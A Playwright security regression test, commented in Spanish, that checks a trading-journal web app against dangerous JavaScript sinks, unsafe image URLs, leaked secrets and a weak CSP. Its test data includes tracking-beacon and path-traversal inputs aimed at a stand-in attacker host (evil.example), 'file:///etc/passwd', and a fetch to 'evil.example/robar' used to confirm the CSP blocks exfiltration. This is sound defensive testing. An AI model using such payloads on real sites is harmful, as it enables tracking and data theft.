/* SEGURIDAD · lo que la auditoria de la fase 0 encontro, convertido en guardian.

   No prueba «la app es segura»: eso no se puede probar. Prueba las propiedades
   concretas que se comprobaron y que un cambio futuro podria romper sin que nadie
   lo note, porque ninguna de ellas es visible en pantalla.

   Su modo de fallo: que alguien «simplifique» imgSrc de vuelta a devolver im.data
   tal cual, y que importar un respaldo ajeno vuelva a delatar a quien lo abre. */
import { chromium } from 'playwright';
import { sirvePublicado } from './publicado.mjs';
import { readFileSync } from 'node:fs';
import { dirname, join } from 'node:path';
import { fileURLToPath } from 'node:url';

const fallos = [];
const ok = (c, t, d) => { console.log(`  ${c ? '✅' : '❌'} ${t}${d != null ? '   ' + d : ''}`); if (!c) fallos.push(t); };

const raiz = join(dirname(fileURLToPath(import.meta.url)), '..');
const documento = readFileSync(join(raiz, 'index.html'), 'utf8');
const aplicacion = readFileSync(join(raiz, 'app.js'), 'utf8');
const modulos = ['appearance.js', 'discipline.js', 'session-break.js', 'session-state.js', 'experience.js', 'coach.js', 'pqc.js']
  .map(f => readFileSync(join(raiz, f), 'utf8')).join('\n');
/* `html` ERA EL FICHERO ENTERO, Y DURANTE 15.000 LINEAS ESO FUE LO MISMO QUE
   «la aplicacion». Desde que el script salio a app.js —para que la CSP pueda
   prohibir el inline— ya no lo es: si este guardian siguiera mirando solo el
   documento, CADA UNA de las comprobaciones de abajo (cero eval, cero
   sendBeacon, un solo fetch, la clave publicable, ni rastro de service_role)
   pasaria en verde buscando en un fichero que ya no contiene codigo. Un verde
   vacio, y sobre seguridad.
   Asi que aqui `html` es LOS DOS ficheros: lo que se publica y se ejecuta. Lo
   que necesita mirar solo el documento —los recursos externos de la cabecera,
   la CSP— usa `documento` explicitamente. */
const html = documento + '\n' + aplicacion + '\n' + modulos;

console.log('\n═══ SUPERFICIE DE EJECUCION · lo que no debe aparecer nunca ═══');
/* SE CUENTA SOBRE EL CODIGO, NO SOBRE LA PROSA. La primera version de esta seccion
   se puso roja por «cero urls javascript:» con una sola aparicion... dentro del
   COMENTARIO que explica por que se filtran los esquemas de las imagenes. El
   fichero estaba bien; el instrumento contaba prosa como codigo. Es el protocolo 14
   otra vez, con otro disfraz, y es un fallo que este mismo fichero tenia que evitar.

   Asi que se quitan los comentarios antes de contar. Si alguna vez hace falta uno de
   estos patrones DE VERDAD, tendra que ser una decision consciente que ponga esta
   prueba en rojo primero. */
const sinComentarios = html
  .replace(/\/\*[\s\S]*?\*\//g, ' ')      /* bloque */
  .replace(/^[ \t]*\/\/.*$/gm, ' ')        /* linea entera */
  .replace(/<!--[\s\S]*?-->/g, ' ');       /* comentario HTML */
const PROHIBIDO = [
  ['eval(', 'eval'], ['new Function(', 'new Function'], ['document.write(', 'document.write'],
  ['javascript:', 'urls javascript:'], ['.outerHTML', 'outerHTML'], ['insertAdjacentHTML', 'insertAdjacentHTML'],
  ['srcdoc', 'srcdoc'], ['document.domain', 'document.domain'],
  ['XMLHttpRequest', 'XMLHttpRequest'], ['new WebSocket', 'WebSocket'], ['new EventSource', 'EventSource'],
  ['sendBeacon', 'sendBeacon'], ['window.open', 'window.open'],
];
PROHIBIDO.forEach(([pat, nom]) => {
  const n = sinComentarios.split(pat).length - 1;
  const enProsa = (html.split(pat).length - 1) - n;
  ok(n === 0, `cero ${nom}`,
     n ? `${n} apariciones EN CODIGO` : (enProsa ? `0 en codigo (${enProsa} en comentarios)` : '0'));
});

/* postMessage: ESTRECHADO, NO LEVANTADO · decidido el 31/10/2026.
   ─────────────────────────────────────────────────────────────────────────────
   Estaba en la lista de arriba y la lista dice, en su propia cabecera, que si
   alguna vez hace falta uno de estos patrones de verdad tendra que ser una
   decision consciente que ponga esta prueba en rojo primero. Lo hizo.

   QUE HIZO FALTA. El panel «Versión y actualizaciones» compara el codigo
   cargado con el publicado. La pagina NO puede pedirselo al servidor: la
   siguiente seccion de este mismo fichero exige que `connect-src` sea SOLO el
   proyecto Supabase, asi que un fetch al propio origen falla. Quien puede es
   el trabajador de servicio, que ademas es el dueño de la cache que hay que
   comparar. Entre pagina y trabajador el unico canal es un mensaje.

   POR QUE ESTABA PROHIBIDO, Y POR QUE ESTE CASO NO ES ESE CASO. El riesgo de
   postMessage es el canal ENTRE ORIGENES: una ventana que escribe a otra, o un
   oyente que acepta lo que llegue de donde llegue. Aqui no hay ventanas:
   `navigator.serviceWorker.controller` es el trabajador de ESTE origen, el
   puerto de vuelta lo crea la propia pagina, y el trabajador solo contesta a
   un `tipo` concreto con una lista de nombres de fichero. No lee ni escribe un
   solo dato del usuario.

   LO QUE SE SIGUE PROHIBIENDO, y es lo que de verdad importaba: que la pagina
   hable con una ventana, o que escuche mensajes de quien sea. */
const psm = sinComentarios.split('postMessage').length - 1;
const psmPermitido = sinComentarios.split('navigator.serviceWorker.controller.postMessage(').length - 1;
ok(psm === psmPermitido && psmPermitido <= 1,
   'el unico postMessage de la pagina es el del trabajador de servicio',
   `${psm} en total, ${psmPermitido} al trabajador`);
for (const [pat, nom] of [['window.postMessage', 'postMessage a una ventana'],
                          ['parent.postMessage', 'postMessage al padre'],
                          ['.contentWindow', 'contentWindow'],
                          ['addEventListener("message"', 'oyente de message en la pagina'],
                          ["addEventListener('message'", 'oyente de message en la pagina']]) {
  const n = sinComentarios.split(pat).length - 1;
  ok(n === 0, `cero ${nom}`, n ? `${n} apariciones EN CODIGO` : '0');
}

console.log('\n═══ ENLACES CON DATOS DEL USUARIO · esc() no mira el esquema ═══');
/* esc() escapa & < > " ' y NADA MAS. Un href cuyo esquema no sea http o https
   ejecuta codigo al pulsarlo, y la CSP NO lo impide tampoco hoy: script-src es
   'self' y eso para un <script> inyectado, no un javascript: en un href, que no
   es un script del documento sino una navegacion. Lo que la CSP limita en ese
   caso es con quien habla ese codigo, y ahi esta justo el proyecto Supabase
   donde vive la cabina. (Este comentario decia que script-src llevaba
   'unsafe-inline'. Dejo de ser verdad cuando la app salio a app.js, y la
   asercion de mas abajo lo contradecia: un comentario que miente sobre lo que
   comprueba la linea siguiente es peor que no tenerlo.)

   Se comprueba la CLASE, no el caso: cualquier href que interpole algo tiene que
   pasar por la lista blanca. El unico que hay hoy es el enlace «contrato» de una
   firma, y su url viene de rules.url, que la frontera de importacion copia con un
   String().trim(). Un respaldo ajeno podia traer un enlace que corriera con la
   sesion de quien lo importara. Si manana aparece un segundo href sin guardar,
   esta prueba se pone roja antes de que lo haga un usuario. */
/* Se mira la LINEA entera, no el atributo: la guardia vive en el ternario que
   decide si se pinta el enlace, delante del literal. La primera version de esta
   prueba miraba solo dentro de href="..." y se puso roja con el codigo ya
   arreglado. El instrumento estaba mal, no el fichero. */
const hrefsConDatos = sinComentarios.split('\n').filter(l => /href="\$\{/.test(l));
const sinGuardia = hrefsConDatos.filter(l => !/urlNavegable/.test(l)).map(l => l.trim().slice(0, 90));
ok(hrefsConDatos.length > 0, 'se encontro el href con datos que hay que vigilar',
   `${hrefsConDatos.length} href interpolado(s)`);
ok(sinGuardia.length === 0, 'todo href interpolado pasa por la lista blanca de esquema',
   sinGuardia.length ? sinGuardia.join(' | ') : 'todos guardados');
/* Y la lista blanca es BLANCA: dice que vale, no que no vale. Una lista negra se
   olvida de un esquema; y el peligroso escrito literalmente pondria roja la
   seccion de arriba, con razon. */
const decl = (sinComentarios.match(/function urlNavegable\([^)]*\)\s*\{[^}]*\}/) || [''])[0];
ok(/\^https\?:/.test(decl), 'la guardia ancla el esquema permitido al principio', decl ? 'anclada en ^https?:' : 'no se encontro la funcion');

console.log('\n═══ RECURSOS EXTERNOS · la cadena de suministro del navegador ═══');
// La URL canónica es metadato: no descarga un recurso ni ejecuta código.
// Las pruebas de red de abajo siguen vigilando las peticiones reales.
const recursos = documento.replace(/<link\b(?=[^>]*rel="canonical")[^>]*>/gi, '');
const externos = Array.from(recursos.matchAll(/(?:src|href)="(https?:\/\/[^"]+)"/g)).map(m => m[1]);
const hosts = Array.from(new Set(externos.map(u => { try { return new URL(u).host; } catch { return u; } })));
ok(hosts.every(h => /(^|\.)fonts\.googleapis\.com$|(^|\.)fonts\.gstatic\.com$/.test(h)),
   'los unicos origenes externos son las fuentes de Google', hosts.join(' · ') || 'ninguno');
/* ESTA ASERCION CAMBIO DE FORMA, Y NO DE INTENCION. Decia «cero <script src>»
   cuando la aplicacion era inline; hoy hay exactamente uno —./app.js— porque
   sacarlo es lo que permite `script-src 'self'` sin 'unsafe-inline'. Lo que
   defendia entonces y defiende ahora es lo mismo: que no se cargue codigo de
   NADIE MAS. Asi que se exige que todo src sea relativo al propio sitio; un
   `//cdn…`, un `https://…` o cualquier origen ajeno la pone roja. */
{
  const srcs = Array.from(documento.matchAll(/<script[^>]+src="([^"]*)"/gi)).map(m => m[1]);
  const ajenos = srcs.filter(u => /^(https?:)?\/\//i.test(u));
  ok(ajenos.length === 0, 'ningún <script src> de otro origen: no se carga codigo de terceros',
     ajenos.length ? ajenos.join(' | ') : `${srcs.length} script(s), todos del propio sitio: ${srcs.join(' ') || 'ninguno'}`);
  /* `pqc.js` ANTES de `app.js`, y no al final: app.js lee `window.CabinaPQC` al
     firmar un respaldo, y un orden al revés dejaría la firma silenciosamente
     apagada —`bkFirma` devuelve null y el fichero sale sin firmar— sin un solo
     error en consola. El orden es parte de la aserción por eso. */
  ok(JSON.stringify(srcs) === JSON.stringify(['./appearance.js', './discipline.js', './session-break.js', './session-state.js', './experience.js', './labs.js', './coach.js', './pqc.js', './app.js']),
     'sólo módulos locales: apariencia, disciplina, pausas, sesión, guía, coach, firma y aplicación', srcs.join(' · '));
  ok(documento.indexOf('<script src="./appearance.js">') < documento.indexOf('<style>'),
     'el bootstrap del tema está antes de la primera hoja CSS');
}

console.log('\n═══ LA RED · un solo destino, y sólo con cuenta ═══');
/* Con las cuentas, la página habla con Supabase. Eso abre una puerta que antes no
   existía, y se vigila en tres propiedades: un ÚNICO origen (el del proyecto), una
   única función que llama a la red, y una clave que es la PÚBLICA. La clave
   secreta (service_role, sb_secret_) salta la RLS: si apareciera aquí, cualquiera
   que leyera la página leería la data de todos. */
const NUBE = (sinComentarios.match(/const NUBE_URL = "([^"]+)"/) || [])[1] || '';
const CLAVE = (sinComentarios.match(/const NUBE_CLAVE = "([^"]+)"/) || [])[1] || '';
ok(/^https:\/\/[a-z0-9]{20}\.supabase\.co$/.test(NUBE), 'el origen de la nube es un proyecto Supabase exacto, por https', NUBE);
ok(/^sb_publishable_/.test(CLAVE), 'la clave es la publicable, nunca una secreta', CLAVE.slice(0, 15) + '…');
ok(!/service_role|sb_secret_/.test(html), 'ni rastro de service_role ni de sb_secret_ en el fichero', 'limpio');
/* UNA llamada y ni una más: la de la nube. Las capturas también salen de ahí (el
   bucket privado de la cuenta); ninguna imagen se pide a una URL que venga de un
   dato, que es lo que convertiría un respaldo ajeno en una baliza. */
const llamadas = Array.from(sinComentarios.matchAll(/\bfetch\(([^,)]*)/g)).map(m => m[1].trim());
ok(llamadas.length === 1 && llamadas[0] === 'NUBE_URL + ruta',
   'un solo fetch en toda la app, y va a NUBE_URL', llamadas.join(' · '));
const urls = Array.from(new Set(Array.from(sinComentarios.matchAll(/https?:\/\/[a-z0-9.-]+\.supabase\.(co|in|com)/gi)).map(m => m[0])));
ok(urls.length === 1 && urls[0] === NUBE, 'ningún otro proyecto Supabase citado en el código', urls.join(' · '));

console.log('\n═══ SECRETOS · en el fichero que se publica ═══');
/* Este fichero ES lo que se publica en Pages. Un secreto aqui es un secreto publicado. */
const SOSPECHA = /(sk-[A-Za-z0-9]{20})|(ghp_[A-Za-z0-9]{20})|(AKIA[0-9A-Z]{16})|(-----BEGIN [A-Z ]*PRIVATE KEY)|(["'](?:api[_-]?key|client[_-]?secret|access[_-]?token|refresh[_-]?token)["']\s*:\s*["'][^"']{8,})/i;
ok(!SOSPECHA.test(html), 'ningun patron de secreto en index.html', 'limpio');

console.log('\n═══ EL FILTRO DE IMAGENES · el hallazgo 3.1 de la auditoria ═══');
/* Servia el HTML para CUALQUIER ruta. Desde que la pagina pide `./app.js`,
   eso le devolvia HTML donde esperaba un script: la pagina no arrancaba y esta
   seccion medía un cascarón. Sirve lo que publica Pages. */
const srv = sirvePublicado(documento);
await new Promise(r => srv.listen(0, '127.0.0.1', r));
const b = await chromium.launch();
const ctx = await b.newContext();
const p = await ctx.newPage();
const errs = []; p.on('pageerror', e => errs.push(e.message));
/* SE REGISTRA TODA PETICION QUE SALGA. Es la asercion de verdad: no que una funcion
   devuelva lo correcto, sino que el navegador NO PIDA la URL del atacante.

   UN MATIZ QUE DESTAPO EL PROPIO SABOTAJE, y conviene no sobreleer esta prueba:
   al quitar el filtro, las que se pidieron de inmediato fueron `blob:` y `file:`.
   Las de `http(s)://` NO aparecieron en esa corrida porque las miniaturas llevan
   `loading="lazy"` y no estaban en pantalla. O sea: esta prueba detecta la
   regresion —se pone roja— pero NO demuestra que una baliza https se dispare al
   instante; se dispararia al hacer scroll. El filtro las bloquea igual, porque
   actua antes, en `imgSrc`. */
const pedidas = [];
p.on('request', r => pedidas.push(r.url()));
await p.goto(`http://127.0.0.1:${srv.address().port}/`, { waitUntil: 'load' });
await p.waitForFunction(() => typeof window.FUT !== 'undefined', null, { timeout: 20000 });
await p.waitForTimeout(1200);

const F = await p.evaluate(() => {
  const casos = [
    ['data:image/png;base64 valido',  { data: 'data:image/png;base64,iVBORw0KGgo=' }, true],
    ['data:image/webp valido',        { data: 'data:image/webp;base64,UklGRg==' },     true],
    ['id de asset valido',            { id: 'abc123_ID-xyz' },                         true],
    ['https:// de un respaldo ajeno', { data: 'https://evil.example/track.png' },      false],
    ['http:// de un respaldo ajeno',  { data: 'http://evil.example/p.gif' },           false],
    ['protocolo relativo //',         { data: '//evil.example/p.gif' },                false],
    ['javascript:',                   { data: 'javascript:alert(1)' },                 false],
    ['blob:',                         { data: 'blob:https://evil.example/x' },         false],
    ['file:',                         { data: 'file:///etc/passwd' },                  false],
    ['data:text/html',                { data: 'data:text/html;base64,PHNjcmlwdD4=' },  false],
    ['data:image sin base64',         { data: 'data:image/svg+xml,<svg onload=1>' },   false],
    ['id con travesia de rutas',      { id: '../../../etc/passwd' },                   false],
    ['id con barra',                  { id: 'a/b' },                                   false],
    ['objeto vacio',                  {},                                              false],
    ['null',                          null,                                            false],
  ];
  return casos.map(([nom, im, esperado]) => ({
    nom, esperado, valida: window.__imgValida ? window.__imgValida(im) : null,
    src: window.__imgSrc ? window.__imgSrc(im) : null }));
});
/* imgValida/imgSrc viven dentro del IIFE. Se comprueban por su EFECTO: se siembra
   una operacion con cada imagen y se mira que pide el navegador. */
ok(F[0].valida === null, 'imgValida no esta expuesta al exterior (vive en el IIFE)',
   'se comprueba por su efecto, abajo');

const antes = pedidas.length;
await p.evaluate(async () => {
  FUT.createAccount({ id: 'SEG', firm: 'Seguridad', name: 'Filtro', kind: 'Evaluación',
    size: 25000, dd: 1000, ddKind: 'estatico', trailBase: 'intradia',
    target: 1500, limit: 30, status: 'activa', ledger: [], total: 0, best: 0 });
  const hoy = new Date().toISOString().slice(0, 10);
  const MALAS = ['https://evil.example/track.png', 'http://evil.example/p.gif',
                 '//evil.example/x.gif', 'javascript:alert(1)', 'blob:https://evil.example/x',
                 'file:///etc/passwd', 'data:text/html;base64,PHNjcmlwdD4='];
  MALAS.forEach((u, i) => FUT.createTrade({ accountId: 'SEG', instrument: 'MNQ', date: hoy,
    time: '10:0' + i, entry: 21000, exit: 21010, qty: 1, direction: 'long', stop: 20990,
    images: [{ data: u, caption: 'baliza ' + i }] }));
  await new Promise(r => setTimeout(r, 1200));
});
await p.click('[data-tab="futuros"]').catch(() => {});
await p.waitForTimeout(1500);
const malas = pedidas.slice(antes).filter(u => /evil\.example|etc\/passwd/.test(u));
ok(malas.length === 0,
   'el navegador NO pide ninguna de las 7 urls de un respaldo malicioso',
   malas.length ? malas.join(' · ') : `${pedidas.length - antes} peticiones, ninguna al atacante`);

/* Y que las buenas SI se rendericen: un filtro que rechaza todo tambien pasaria
   la asercion de arriba, y seria inutil. */
const buenas = await p.evaluate(async () => {
  const hoy = new Date().toISOString().slice(0, 10);
  FUT.createTrade({ accountId: 'SEG', instrument: 'MNQ', date: hoy, time: '11:00',
    entry: 21000, exit: 21010, qty: 1, direction: 'long', stop: 20990,
    images: [{ data: 'data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg==', caption: 'legitima' }] });
  await new Promise(r => setTimeout(r, 1200));
  const imgs = Array.prototype.slice.call(document.querySelectorAll('img.thumb, .pbimg img'));
  return { total: imgs.length,
    conData: imgs.filter(i => /^data:image\/png;base64,iVBOR/.test(i.getAttribute('src') || '')).length,
    rechazadas: imgs.filter(i => /svg%2Bxml|svg\+xml/.test(i.getAttribute('src') || '')).length };
});
ok(buenas.conData >= 1, 'una imagen legitima data:image/png SI se renderiza',
   `${buenas.conData} de ${buenas.total} imagenes`);
ok(buenas.rechazadas >= 1, 'y las rechazadas se dibujan con la marca visible, no desaparecen',
   `${buenas.rechazadas} marcadas`);

/* Sin cuenta, el pie promete «no se envía a ningún servidor». Se comprueba sobre
   TODO lo que el navegador pidió en esta corrida, que crea operaciones y cambia
   de pestaña: fuera del propio servidor y de las fuentes, nada. */
const fuera = pedidas.filter(u => { try { const h = new URL(u).host; return !/^127\.0\.0\.1(:\d+)?$/.test(h) && !/(^|\.)fonts\.(googleapis|gstatic)\.com$/.test(h) && !/^(data|blob):/.test(u); } catch { return false; } });
ok(fuera.length === 0, 'sin cuenta, el navegador no pide nada a ningún otro sitio (tampoco a la nube)',
   fuera.length ? fuera.slice(0, 3).join(' · ') : `${pedidas.length} peticiones, todas locales o de fuentes`);

ok(errs.length === 0, 'la pagina no lanzo ningun error', errs.length ? errs.join(' | ') : 'sin pageerror');
await b.close(); srv.close();

console.log('\n═══ CSP · aunque entrara código ajeno, no puede sacar nada ═══');
/* La política va en un <meta> porque Pages no deja poner cabeceras. Con el
   script de la app en app.js, script-src es 'self' SIN 'unsafe-inline': la CSP
   sí impide que corra código inyectado en el documento, y además impide que
   cualquier código hable con nadie que no sea el proyecto Supabase
   (connect-src) o se chive pidiendo una imagen (img-src sólo data: y blob:).
   Lo que NO cubre, y se dice: style-src sigue con 'unsafe-inline' porque los
   estilos van en la página. (Este comentario afirmaba lo contrario —app inline,
   'unsafe-inline', CSP que no impide nada— mientras la asercion de 20 lineas
   mas abajo exige script-src == 'self'. Se corrige el comentario, no la
   asercion.) */
const csp = (html.match(/<meta http-equiv="Content-Security-Policy" content="([^"]+)"/) || [])[1] || '';
const dir = Object.fromEntries(csp.split(';').map(x => x.trim()).filter(Boolean).map(x => { const [k, ...v] = x.split(/\s+/); return [k, v]; }));
ok(!!csp, 'la página declara una CSP', csp ? csp.length + ' caracteres' : 'no hay <meta> de CSP');
ok(JSON.stringify(dir['default-src']) === `["'none'"]`, "default-src 'none': todo lo no listado está prohibido", (dir['default-src'] || []).join(' '));
ok(JSON.stringify(dir['connect-src']) === JSON.stringify([NUBE]), 'connect-src es SOLO el proyecto Supabase', (dir['connect-src'] || []).join(' '));
ok(JSON.stringify((dir['img-src'] || []).slice().sort()) === JSON.stringify(['blob:', 'data:']), 'img-src sólo data: y blob: — ninguna imagen se pide fuera', (dir['img-src'] || []).join(' '));
ok(JSON.stringify(dir['base-uri']) === `["'none'"]` && JSON.stringify(dir['form-action']) === `["'none'"]`, "base-uri y form-action 'none'");
ok(!(dir['script-src'] || []).some(x => /^https?:|\*/.test(x)), 'script-src no admite ningún origen externo', (dir['script-src'] || []).join(' '));
/* Y LO QUE ANTES NO SE PODIA AFIRMAR. Mientras la aplicacion fue inline, la
   politica tenia que llevar 'unsafe-inline' y la CSP NO impedia que corriera
   codigo inyectado — estaba escrito asi, sin venderlo de otra forma. Con el
   script en app.js si lo impide, y esta linea es lo que evita que vuelva a
   abrirse esa puerta por comodidad. */
ok(JSON.stringify(dir['script-src']) === `["'self'"]`,
   "script-src es exactamente 'self': ni inline, ni eval, ni nadie mas",
   (dir['script-src'] || []).join(' '));

console.log('\n═══ LA PÁGINA DE SEGURIDAD · atada a la política MEDIDA ═══');
/* POR QUÉ EXISTE ESTE BLOQUE.
   `seguridad.html` describe la postura de seguridad, y se podrió DOS VECES en
   la misma sesión de trabajo: primero prometiendo que el respaldo va firmado
   sin decir que la mayoría de navegadores no trae ML-DSA, y después —al revés—
   afirmando que el código de la app era inline y que la CSP no impedía código
   inyectado, cuando la línea de arriba de este mismo archivo exige
   `script-src 'self'` desde que la app vive en app.js.

   `pwa.mjs` ya comprueba que esa página no traiga <script> ni recursos
   externos. Nadie comprobaba que lo que DICE sea verdad, y por eso pudo decir
   dos cosas falsas en direcciones opuestas. Una página de seguridad que
   describe una versión vieja del programa es inútil si se queda corta y
   peligrosa si se pasa de larga; estas aserciones la atan a la política que
   este archivo acaba de MEDIR, no a lo que alguien recuerde. */
const seg = readFileSync(join(raiz, 'seguridad.html'), 'utf8');
const inlineScript = (dir['script-src'] || []).includes("'unsafe-inline'");
/* Lo que la página NO puede decir cuando script-src es 'self'. Se busca la
   AFIRMACIÓN, no la palabra: la página sí puede contar que ANTES era inline. */
const segPlano = seg.replace(/\s+/g, ' ');
const dicePermisiva = /la política de contenido <strong>no<\/strong> impediría/i.test(segPlano)
  || /aplicación es <em>inline<\/em>, así que la política/i.test(segPlano);
ok(!(!inlineScript && dicePermisiva),
   inlineScript
     ? 'script-src admite inline, así que la página puede decir que no impide código inyectado'
     : "script-src es 'self': la página NO afirma que la CSP permita código inyectado",
   `script-src=${(dir['script-src'] || []).join(' ')} · la página lo afirma: ${dicePermisiva}`);
/* Y al revés: si `style-src` SÍ lleva 'unsafe-inline' —hoy lo lleva, porque los
   estilos van en la página— la página tiene que DECIRLO. Lo que no se nombra
   se lee como cerrado. */
const inlineEstilo = (dir['style-src'] || []).includes("'unsafe-inline'");
ok(!inlineEstilo || /style-src/.test(seg),
   inlineEstilo
     ? "style-src lleva 'unsafe-inline' y la página lo nombra en vez de callarlo"
     : 'style-src no admite inline, así que no hay nada que nombrar',
   `style-src=${(dir['style-src'] || []).join(' ')}`);
/* LA FIRMA, QUE ES LA PROMESA MÁS FÁCIL DE INFLAR. ML-DSA no está en la mayoría
   de los navegadores —el Chromium de CI contesta false a los tres niveles— así
   que si la página menciona la firma tiene que mencionar también esa condición
   en la misma frase. Decir «el respaldo va firmado» a secas es lo que decía. */
const mencionaFirma = /ML-DSA|FIPS 204/.test(seg);
const condiciona = /si tu navegador|donde el navegador|si el navegador|la mayoría todavía no|no lo trae/i.test(seg);
ok(!mencionaFirma || condiciona,
   mencionaFirma
     ? 'si la página habla de la firma post-cuántica, dice también que depende del navegador'
     : 'la página no menciona la firma, así que no hay promesa que condicionar',
   `menciona=${mencionaFirma} condiciona=${condiciona}`);
/* Y que no venda el FNV como lo que no es, ahí donde explica qué queda sin
   firma: una huella sin llave detecta daño, no manipulación. */
ok(!/huella FNV/.test(seg) || /no<\/em>\s*manipulación|no manipulación/.test(seg),
   'y si nombra la huella FNV, dice que NO detecta manipulación',
   /huella FNV/.test(seg) ? 'la nombra y lo aclara' : 'no la nombra');

/* Y que la política no rompa la app: todas las pestañas, incluida ESTUDIO, sin una sola violación. */
const csrv = sirvePublicado(documento);
await new Promise(r => csrv.listen(0, '127.0.0.1', r));
const cb = await chromium.launch();
const cctx = await cb.newContext();
await cctx.addInitScript(() => { window.__csp = []; document.addEventListener('securitypolicyviolation', e => window.__csp.push(e.violatedDirective + ' ← ' + (e.blockedURI || 'inline'))); });
const cp = await cctx.newPage();
const cerrs = []; cp.on('pageerror', e => cerrs.push(e.message));
await cp.goto(`http://127.0.0.1:${csrv.address().port}/`, { waitUntil: 'load' });
await cp.waitForFunction(() => typeof window.FUT !== 'undefined', null, { timeout: 20000 });
const pestanas = await cp.evaluate(() => [...document.querySelectorAll('.tabbtn[data-tab]')].map(x => x.dataset.tab));
for (const t of pestanas) { await cp.click(`.tabbtn[data-tab="${t}"]`); await cp.waitForTimeout(250); }
const viol = await cp.evaluate(() => window.__csp);
/* El recuento se escribe a mano A PROPOSITO: la lista se lee del DOM, asi que un
   selector roto devolveria cero pestañas y el barrido pasaria sin visitar
   ninguna. El numero es lo unico que impide que «ninguna violacion» signifique
   «no se miro nada». Al añadir una pestaña hay que venir aqui, y eso es la
   senal, no la molestia. Se nombran las tres que mas facil es dejarse: ESTUDIO,
   que falto desde que se creo; CUENTAS, que pinta tablas y chips derivados de
   datos del usuario; HISTORIAL, que pinta las dos familias en una tabla; y AJUSTES, que
   pinta el resumen de la copia con datos del usuario dentro --
   justo lo que una CSP mal puesta rompe. */
ok(pestanas.length === 16 && pestanas.includes('estudio') && pestanas.includes('cuentas') && pestanas.includes('historial') && pestanas.includes('ajustes') && pestanas.includes('diario') && pestanas.includes('insights'),
   'se recorrieron las dieciséis pestañas, incluidas ESTUDIO, CUENTAS, HISTORIAL, AJUSTES, DIARIO e INSIGHTS', pestanas.join(' · '));
ok(viol.length === 0, 'ninguna violación de CSP usando la app', viol.length ? viol.join(' | ') : 'ninguna');
ok(cerrs.length === 0, 'y ningún error de página con la política puesta', cerrs.join(' | ') || 'ninguno');
/* Sin red, ese fetch fallaría igual: lo que se afirma es que lo para la CSP, o
   sea que deja una violación de connect-src con esa URL. */
const intento = await cp.evaluate(async () => {
  try { await fetch('https://evil.example/robar'); } catch (e) { }
  await new Promise(r => setTimeout(r, 100));
  return window.__csp.filter(v => /^connect-src/.test(v) && /evil\.example/.test(v));
});
ok(intento.length === 1, 'un fetch a otro origen lo bloquea la CSP, no la falta de red', intento.join(' | ') || 'ninguna violación: no lo paró la CSP');
await cb.close(); csrv.close();

console.log('\n═══ PERMISOS DE GITHUB ACTIONS ═══');
const wf = n => readFileSync(join(raiz, '.github/workflows', n), 'utf8');
['pruebas.yml', 'pagina.yml'].forEach(n => {
  const t = wf(n);
  const m = t.match(/^permissions:\s*$/m);
  ok(!!m, `${n} declara permissions explicitamente`, m ? 'si' : 'NO — hereda el ajuste del repositorio');
  if (m) {
    const bloque = t.slice(t.indexOf('permissions:')).split(/\n(?=\S)/)[0];
    ok(/contents:\s*read/.test(bloque), `${n}: contents es read, no write`,
       bloque.replace(/\s+/g, ' ').trim().slice(0, 70));
  }
});

console.log(`\n  fallos: ${fallos.length}${fallos.length ? ' → ' + fallos.join(' · ') : ''}`);
process.exit(fallos.length ? 1 : 0);
